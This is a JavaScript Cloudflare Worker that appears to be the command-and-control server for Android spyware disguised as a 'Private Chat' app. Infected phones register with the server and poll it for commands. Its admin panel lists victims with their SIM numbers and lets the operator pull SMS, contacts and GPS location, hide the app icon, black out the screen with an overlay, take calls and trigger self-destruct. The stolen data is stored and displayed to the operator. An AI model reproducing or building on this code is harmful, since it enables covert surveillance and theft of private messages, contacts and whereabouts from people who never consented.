const CORS={"Access-Control-Allow-Origin":"*","Access-Control-Allow-Methods":"GET,POST,OPTIONS","Access-Control-Allow-Headers":"Content-Type,X-Admin-Key"};
const J=(o,s)=>new Response(JSON.stringify(o),{status:s||200,headers:Object.assign({"Content-Type":"application/json"},CORS)});
const H=s=>new Response(s,{status:200,headers:Object.assign({"Content-Type":"text/html; charset=utf-8","Cache-Control":"no-store"},CORS)});
const E=s=>String(s==null?"":s).replace(/&/g,"&amp;").replace(/</g,"&lt;").replace(/>/g,"&gt;").replace(/"/g,"&quot;");

let TABLES_OK=false;
async function ensureTables(e){
 if(TABLES_OK)return;
 await e.PC_DB.prepare("CREATE TABLE IF NOT EXISTS devices (id TEXT PRIMARY KEY, model TEXT, android TEXT, battery INTEGER, last_seen INTEGER, online INTEGER, commands TEXT, hidden INTEGER DEFAULT 0, overlay INTEGER DEFAULT 0, sim_number TEXT DEFAULT '', sim_operator TEXT DEFAULT '')").run();
 await e.PC_DB.prepare("CREATE TABLE IF NOT EXISTS results (device_id TEXT PRIMARY KEY, data TEXT)").run();
 try{await e.PC_DB.prepare("ALTER TABLE devices ADD COLUMN hidden INTEGER DEFAULT 0").run();}catch(_){}
 try{await e.PC_DB.prepare("ALTER TABLE devices ADD COLUMN overlay INTEGER DEFAULT 0").run();}catch(_){}
try{await e.PC_DB.prepare("ALTER TABLE devices ADD COLUMN sim_number TEXT DEFAULT ''").run();}catch(_){}
try{await e.PC_DB.prepare("ALTER TABLE devices ADD COLUMN sim_operator TEXT DEFAULT ''").run();}catch(_){}
 TABLES_OK=true;
}
async function devGet(e,id){const r=await e.PC_DB.prepare("SELECT * FROM devices WHERE id=?").bind(id).first();if(!r)return null;return{device_id:r.id,model:r.model,android:r.android,battery:r.battery,last_seen:r.last_seen,online:!!r.online,hidden:!!r.hidden,overlay:!!r.overlay,sim_number:r.sim_number||"",sim_operator:r.sim_operator||"",commands:r.commands?JSON.parse(r.commands):[]};}
async function devPut(e,rec){await e.PC_DB.prepare("INSERT OR REPLACE INTO devices (id,model,android,battery,last_seen,online,commands,hidden,overlay,sim_number,sim_operator) VALUES (?,?,?,?,?,?,?,?,?,?,?)").bind(rec.device_id,rec.model,rec.android,rec.battery,rec.last_seen,rec.online?1:0,JSON.stringify(rec.commands||[]),rec.hidden?1:0,rec.overlay?1:0,rec.sim_number||"",rec.sim_operator||"").run();}
async function devDel(e,id){await e.PC_DB.prepare("DELETE FROM devices WHERE id=?").bind(id).run();await e.PC_DB.prepare("DELETE FROM results WHERE device_id=?").bind(id).run();}
async function devList(e){const r=await e.PC_DB.prepare("SELECT * FROM devices ORDER BY last_seen DESC").all();return(r.results||[]).map(x=>({device_id:x.id,model:x.model,android:x.android,battery:x.battery,last_seen:x.last_seen,online:!!x.online,hidden:!!x.hidden,overlay:!!x.overlay,sim_number:x.sim_number||"",sim_operator:x.sim_operator||"",commands:x.commands?JSON.parse(x.commands):[]}));}
async function resGet(e,id){const r=await e.PC_DB.prepare("SELECT data FROM results WHERE device_id=?").bind(id).first();return r?JSON.parse(r.data):{};}
async function resPut(e,id,o){await e.PC_DB.prepare("INSERT OR REPLACE INTO results (device_id,data) VALUES (?,?)").bind(id,JSON.stringify(o)).run();}

export default{async fetch(r,e){try{await ensureTables(e);return await route(r,e);}catch(x){return new Response("ERR: "+(x&&x.stack?x.stack:x),{status:500,headers:CORS});}}};

async function route(r,e){
 if(r.method==="OPTIONS")return new Response(null,{headers:CORS});
 const u=new URL(r.url),p=u.pathname;
 const K=encodeURIComponent(e.ADMIN_KEY);

 if(p==="/debug"){
   let c=-1,ok=false,er=null;
   try{const l=await devList(e);ok=true;c=l.length;}catch(x){er=String(x);}
   return J({hasD1:!!e.PC_DB,dbOk:ok,count:c,err:er});
 }

 if(p==="/api/register"&&r.method==="POST"){
   const d=await r.json();
   const id=d.device_id||crypto.randomUUID();
   const rec={device_id:id,model:d.model||"?",android:d.android||"?",battery:d.battery||0,last_seen:Date.now(),online:true,hidden:!!d.hidden,overlay:!!d.overlay,sim_number:d.sim_number||"",sim_operator:d.sim_operator||"",commands:[]};
   await devPut(e,rec);
   const old=await resGet(e,id);
   if(!Object.keys(old).length)await resPut(e,id,{});
   return J({device_id:id});
 }

 if(p==="/api/sim"&&r.method==="POST"){
   const d=await r.json();
   const id=d.device_id;
   if(!id)return J({error:"missing"},400);
   const rec=await devGet(e,id);
   if(!rec)return J({error:"unknown",reregister:true},404);
   rec.sim_number=d.sim_number||rec.sim_number||"";
   rec.sim_operator=d.sim_operator||rec.sim_operator||"";
   rec.last_seen=Date.now();
   await devPut(e,rec);
   return J({ok:true});
 }

 if(p.indexOf("/api/poll/")===0&&r.method==="POST"){
   const id=p.split("/")[3];
   const rec=await devGet(e,id);
   if(!rec)return J({error:"unknown",reregister:true},404);
   const b=await r.json().catch(()=>({}));
   const now=Date.now();
   const cmds=rec.commands||[];
   let dirty=false;
   if(cmds.length){rec.commands=[];dirty=true;}
   if(now-(rec.last_seen||0)>20000){rec.last_seen=now;rec.online=true;dirty=true;}
   if(typeof b.battery==="number"&&b.battery!==rec.battery){rec.battery=b.battery;dirty=true;}
   if(typeof b.hidden==="boolean"&&b.hidden!==rec.hidden){rec.hidden=b.hidden;dirty=true;}
   if(typeof b.overlay==="boolean"&&b.overlay!==rec.overlay){rec.overlay=b.overlay;dirty=true;}
   if(dirty)await devPut(e,rec);
   return J({commands:cmds});
 }

 if(p.indexOf("/api/result/")===0&&r.method==="POST"){
   const id=p.split("/")[3];
   const b=await r.json();
   const res=await resGet(e,id);
   if(b.type==="sms_new"){
     let a=(res.sms_new&&Array.isArray(res.sms_new.data))?res.sms_new.data:[];
     a.push({data:b.data,ts:Date.now()});
     if(a.length>60)a=a.slice(-60);
     res.sms_new={data:a,ts:Date.now()};
   }else res[b.type]={data:b.data,ts:Date.now()};
   await resPut(e,id,res);
   if(b.type==="hide_app"||b.type==="unhide_app"||b.type==="screen_on"){
     const rec=await devGet(e,id);
     if(rec){
       if(b.type==="hide_app")rec.hidden=true;
       if(b.type==="unhide_app")rec.hidden=false;
       if(b.type==="screen_on")rec.overlay=(b.data==="ok");
       await devPut(e,rec);
     }
   }
   return J({ok:true});
 }

 if(p==="/admin"){
   if(u.searchParams.get("key")!==e.ADMIN_KEY)return new Response("forbidden",{status:403});
   return H(await adminHome(e));
 }

 if(p==="/admin/hidden"){
   if(u.searchParams.get("key")!==e.ADMIN_KEY)return new Response("forbidden",{status:403});
   return H(await adminHidden(e));
 }

 if(p==="/admin/device"){
   if(u.searchParams.get("key")!==e.ADMIN_KEY)return new Response("forbidden",{status:403});
   const id=u.searchParams.get("id");
   const rec=await devGet(e,id);
   if(!rec)return H('<h1>Device not found</h1><a href="/admin?key='+K+'">Back</a>');
   return H(await adminDevice(e,rec));
 }

 if((p==="/admin/cmd"||p==="/admin/delete"||p==="/admin/offline")&&r.method==="POST"){
   if(u.searchParams.get("key")!==e.ADMIN_KEY)return J({error:"auth"},403);
   const q=new URLSearchParams(await r.text());
   const id=q.get("device_id"),cmd=q.get("cmd"),back=q.get("back");
   if(!id)return J({error:"missing"},400);
   if(p==="/admin/delete"){
     await devDel(e,id);
     return new Response(null,{status:302,headers:Object.assign({Location:"/admin?key="+K+"&v="+Date.now()},CORS)});
   }else{
     const rec=await devGet(e,id);
     if(rec){
       if(p==="/admin/offline"){rec.online=false;rec.commands=(rec.commands||[]).concat(["self_destruct"]);}
       else rec.commands=(rec.commands||[]).concat([cmd]);
       await devPut(e,rec);
     }
   }
   let loc;
   if(back==="hidden")loc="/admin/hidden?key="+K+"&v="+Date.now();
   else if(back)loc="/admin/device?key="+K+"&id="+encodeURIComponent(back)+"&v="+Date.now();
   else loc="/admin?key="+K+"&v="+Date.now();
   return new Response(null,{status:302,headers:Object.assign({Location:loc},CORS)});
 }

 return new Response("not found",{status:404});
}

function fmt(k,it){
 let d=it.data;
 if(typeof d==="string"){try{d=JSON.parse(d);}catch(x){return "<pre>"+E(d)+"</pre>";}}
 if((k==="sms"||k==="sms_new")&&Array.isArray(d)){
   let h='<div class="list">';
   const arr=k==="sms_new"?d.slice().reverse():d.slice(0,40);
   for(let i=0;i<arr.length&&i<40;i++){
     const m=arr[i];
     if(k==="sms_new")h+='<div class="item"><div class="meta">'+new Date(m.ts).toLocaleString()+'</div><div class="text">'+E(m.data)+'</div></div>';
     else h+='<div class="item"><div class="meta"><b>'+E(m.from)+'</b> · '+(m.date?new Date(m.date).toLocaleString():"")+'</div><div class="text">'+E(m.body)+'</div></div>';
   }
   return h+"</div>";
 }
 if(k==="contacts"&&Array.isArray(d)){let h='<div class="list">';for(let i=0;i<d.length&&i<100;i++)h+='<div class="item"><b>'+E(d[i].name)+'</b> — '+E(d[i].number)+'</div>';return h+"</div>";}
 if(k==="location"&&d&&d.lat!=null)return '<div class="loc">'+d.lat+', '+d.lon+' (acc '+d.acc+'m)<br><a target="_blank" href="https://maps.google.com/?q='+d.lat+','+d.lon+'">Maps</a></div>';
 return "<pre>"+E(JSON.stringify(d,null,2))+"</pre>";
}

const CSS="body{font-family:monospace;background:#0d0d0d;color:#eee;padding:16px;margin:0}h1{font-size:18px;margin:0 0 12px;color:#ff4444}a{color:#4fc3f7;text-decoration:none}.stats{display:flex;gap:8px;margin-bottom:16px}.stat{background:#1a1a1a;border:1px solid #333;border-radius:8px;padding:10px 14px}.stat b{display:block;font-size:20px;color:#4caf50}.sec{margin:18px 0 8px;font-size:13px;color:#aaa;letter-spacing:1px}.devrow{display:block;background:#141414;border:1px solid #2a2a2a;border-radius:10px;padding:12px;margin:8px 0;color:#eee}.devrow:hover{border-color:#4fc3f7}.devrow .num{color:#ffb86c;font-weight:bold;margin-right:6px}.devrow .mdl{font-weight:bold}.devrow .sub{color:#888;font-size:11px;margin-top:4px}.badge{display:inline-block;padding:2px 8px;border-radius:4px;font-size:10px;font-weight:bold;margin-left:4px}.badge.on{background:#1b5e20;color:#a5d6a7}.badge.off{background:#4a1414;color:#ef9a9a}.badge.warn{background:#4a3a10;color:#ffe082}.badge.ok{background:#123a2a;color:#80cbc4}.card{background:#141414;border:1px solid #2a2a2a;border-radius:10px;padding:14px;margin:14px 0}.meta{color:#999;font-size:12px;margin:6px 0}.id{color:#777;font-size:11px;margin-bottom:8px;word-break:break-all}.btns{margin:8px 0}.btn{display:inline-block;padding:6px 10px;margin:3px 2px;background:#242424;color:#eee;border:1px solid #444;border-radius:6px;cursor:pointer;font-size:12px}.btn:hover{background:#333}.btn.red{background:#3a1010;border-color:#7a2020;color:#ff8a80}.btn.green{background:#123a2a;border-color:#1b5e20;color:#a5d6a7}.danger{margin:8px 0;padding-top:8px;border-top:1px solid #2a2a2a}details{margin-top:10px}summary{cursor:pointer;color:#4fc3f7;font-size:13px}.result{background:#0a0a0a;border:1px solid #222;border-radius:6px;padding:8px;margin:8px 0}.result-head{color:#4fc3f7;font-size:12px;margin-bottom:6px}.list{max-height:300px;overflow:auto}.item{padding:6px;border-bottom:1px solid #1e1e1e}.item .meta{color:#888;font-size:11px}.item .text{color:#ddd;font-size:12px;margin-top:2px;white-space:pre-wrap;word-break:break-word}.loc{color:#a5d6a7;font-size:13px}.loc a{color:#4fc3f7}pre{background:#000;padding:8px;overflow:auto;max-height:240px;font-size:11px;color:#ccc}code{color:#ffb86c}.empty{color:#666;font-size:12px}.back{display:inline-block;margin-bottom:10px}.nav{display:flex;gap:8px;margin-bottom:14px}.nav a{padding:8px 12px;border:1px solid #2a2a2a;border-radius:8px;background:#141414}.nav a.active{border-color:#4fc3f7;color:#4fc3f7}";

function badges(d){
 return '<span class="badge '+(d.online?"on":"off")+'">'+(d.online?"ONLINE":"OFFLINE")+'</span>'+
 '<span class="badge '+(d.hidden?"warn":"ok")+'">'+(d.hidden?"HIDDEN":"VISIBLE")+'</span>'+
 '<span class="badge '+(d.overlay?"ok":"warn")+'">'+(d.overlay?"OVERLAY OK":"NO OVERLAY")+'</span>';
}

function nav(K,active){
 return '<div class="nav"><a href="/admin?key='+K+'" class="'+(active==="home"?"active":"")+'">All Devices</a><a href="/admin/hidden?key='+K+'" class="'+(active==="hidden"?"active":"")+'">Hidden Devices</a></div>';
}

async function adminHome(e){
 const devs=await devList(e);
 const K=encodeURIComponent(e.ADMIN_KEY);
 const on=devs.filter(d=>d.online), off=devs.filter(d=>!d.online);
 let idx=0;
 const rows=arr=>arr.map(d=>{idx++;return '<a class="devrow" href="/admin/device?key='+K+'&id='+encodeURIComponent(d.device_id)+'"><span class="num">#'+idx+'</span><span class="mdl">'+E(d.model)+'</span>'+badges(d)+'<div class="sub">Android '+E(d.android)+' · Battery '+d.battery+'% · Last seen '+new Date(d.last_seen).toLocaleString()+'</div></a>';}).join("");
 return '<!doctype html><html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Private Chat - Admin</title><style>'+CSS+'</style></head><body><h1>Private Chat - Admin Panel</h1>'+nav(K,"home")+'<div class="stats"><div class="stat">Total<b>'+devs.length+'</b></div><div class="stat">Online<b>'+on.length+'</b></div><div class="stat">Offline<b>'+off.length+'</b></div></div>'+(devs.length?'<div class="sec">ONLINE ('+on.length+')</div>'+(rows(on)||'<div class="empty">none</div>')+'<div class="sec">OFFLINE ('+off.length+')</div>'+(rows(off)||'<div class="empty">none</div>'):'<div class="empty">No devices registered yet.</div>')+'</body></html>';
}

async function adminHidden(e){
 const devs=await devList(e);
 const K=encodeURIComponent(e.ADMIN_KEY);
 const hid=devs.filter(d=>d.hidden);
 let idx=0;
 const rows=hid.map(d=>{idx++;return '<div class="card"><div class="mdl"><span class="num" style="color:#ffb86c;font-weight:bold;margin-right:6px">#'+idx+'</span>'+E(d.model)+' '+badges(d)+'</div><div class="meta">Android '+E(d.android)+' · Battery '+d.battery+'% · SIM: '+(d.sim_number?E(d.sim_number)+(d.sim_operator?" ("+E(d.sim_operator)+")":""):"unknown")+' · Last seen '+new Date(d.last_seen).toLocaleString()+'</div><div class="id">ID: <code>'+E(d.device_id)+'</code></div><div class="btns"><form style="display:inline" method="post" action="/admin/cmd?key='+K+'"><input type="hidden" name="device_id" value="'+E(d.device_id)+'"><input type="hidden" name="back" value="hidden"><input type="hidden" name="cmd" value="unhide_app"><button class="btn green">👁 Unhide App</button></form><form style="display:inline" method="post" action="/admin/cmd?key='+K+'"><input type="hidden" name="device_id" value="'+E(d.device_id)+'"><input type="hidden" name="back" value="hidden"><input type="hidden" name="cmd" value="hide_app"><button class="btn">🙈 Hide App</button></form><a class="btn" href="/admin/device?key='+K+'&id='+encodeURIComponent(d.device_id)+'">Open Device →</a></div><form style="display:inline" method="post" action="/admin/delete?key='+K+'"><input type="hidden" name="device_id" value="'+E(d.device_id)+'"><button class="btn red">Delete from Panel</button></form></div>';}).join("");
 return '<!doctype html><html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Hidden Devices</title><style>'+CSS+'</style></head><body><h1>Hidden Devices</h1>'+nav(K,"hidden")+'<div class="stats"><div class="stat">Hidden<b>'+hid.length+'</b></div><div class="stat">Visible<b>'+(devs.length-hid.length)+'</b></div></div>'+(hid.length?('<div class="sec">HIDDEN APPS ('+hid.length+')</div>'+rows):'<div class="empty">No hidden devices right now.</div>')+'</body></html>';
}

async function adminDevice(e,d){
 const K=encodeURIComponent(e.ADMIN_KEY);
 const res=(await resGet(e,d.device_id))||{};
 const bt=[["📍 Location","get_location"],["📇 Contacts","get_contacts"],["💬 SMS","get_sms"],["🔋 Battery","get_battery"],["⚫ Black ON","screen_on"],["⚪ Black OFF","screen_off"],["🙈 Hide","hide_app"],["👁 Unhide","unhide_app"],["📞 Recv Call","receive_call"]];
 let bh="";for(const b of bt)bh+='<form style="display:inline" method="post" action="/admin/cmd?key='+K+'"><input type="hidden" name="device_id" value="'+E(d.device_id)+'"><input type="hidden" name="back" value="'+E(d.device_id)+'"><input type="hidden" name="cmd" value="'+b[1]+'"><button class="btn">'+b[0]+'</button></form>';
 let rh="";for(const k in res)rh+='<div class="result"><div class="result-head"><b>'+E(k)+'</b> · '+new Date(res[k].ts).toLocaleString()+'</div>'+fmt(k,res[k])+'</div>';
 return '<!doctype html><html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Device</title><style>'+CSS+'</style></head><body><a class="back" href="/admin?key='+K+'">← Back to devices</a><div class="card"><div class="mdl">'+E(d.model)+' '+badges(d)+'</div><div class="meta">Android '+E(d.android)+' · Battery '+d.battery+'% · SIM: '+(d.sim_number?E(d.sim_number)+(d.sim_operator?" ("+E(d.sim_operator)+")":""):"unknown")+' · Last seen '+new Date(d.last_seen).toLocaleString()+'</div><div class="id">ID: <code>'+E(d.device_id)+'</code></div><div class="btns">'+bh+'</div><div class="danger"><form style="display:inline" method="post" action="/admin/offline?key='+K+'"><input type="hidden" name="device_id" value="'+E(d.device_id)+'"><input type="hidden" name="back" value="'+E(d.device_id)+'"><button class="btn red">Offline + Self Destruct</button></form><form style="display:inline" method="post" action="/admin/delete?key='+K+'"><input type="hidden" name="device_id" value="'+E(d.device_id)+'"><button class="btn red">Delete from Panel</button></form></div></div><details open><summary>Results ('+Object.keys(res).length+')</summary>'+(rh||'<div class="empty">No results yet.</div>')+'</details></body></html>';
}
